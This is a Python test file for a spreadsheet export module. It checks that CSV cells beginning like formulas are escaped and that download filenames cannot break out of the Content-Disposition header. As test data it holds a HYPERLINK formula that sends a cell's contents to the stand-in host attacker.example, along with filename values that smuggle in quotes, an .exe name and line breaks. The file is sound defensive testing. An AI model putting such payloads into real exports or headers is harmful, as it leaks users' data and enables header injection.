"""Text in a downloaded table is shown by a spreadsheet, never run."""

from __future__ import annotations

import csv
import io
from decimal import Decimal

import pytest

from appcore.shell import spreadsheet

LINK = 'HYPERLINK("http://attacker.example/?x="&A2,"Click to verify")'


def rows(body: bytes) -> list[list[str]]:
    return list(csv.reader(io.StringIO(body.decode("utf-8-sig"))))


@pytest.mark.parametrize("lead", ["=", "+", "-", "@", "\t", "\r"], ids=repr)
def test_text_that_starts_like_a_formula_is_quoted(lead):
    heading, row = rows(spreadsheet.to_csv([lead + "Name", "Value"],
                                           [[lead + LINK, Decimal("-12.50")]]))
    assert heading[0] == "'" + lead + "Name"
    assert row == ["'" + lead + LINK, "-12.50"], "a negative number is not a formula"


def test_ordinary_text_is_left_alone_and_nothing_is_blank():
    body = spreadsheet.to_csv(["Note"], [["a = b"], ["2026-01-05"], [None]])
    assert body.startswith(b"\xef\xbb\xbf"), "Excel reads anything else as another alphabet"
    assert [row[0] if row else "" for row in rows(body)[1:]] == ["a = b", "2026-01-05", ""]


@pytest.mark.parametrize(("name", "file"), [
    ("innings-years", "innings-years.csv"), ("Sam & Kit's plan", "Sam-Kit-s-plan.csv"),
    ('a"; filename="b.exe', "a-filename-b.exe.csv"), ("line\r\nbreak", "line-break.csv"),
    ("数", "download.csv")])
def test_a_name_cannot_break_out_of_its_header(name, file):
    answer = spreadsheet.download(name, ["A"], [[1]])
    assert answer.headers["content-disposition"] == f'attachment; filename="{file}"'
    assert answer.headers["content-type"].startswith("text/csv")
    assert rows(answer.body) == [["A"], ["1"]]
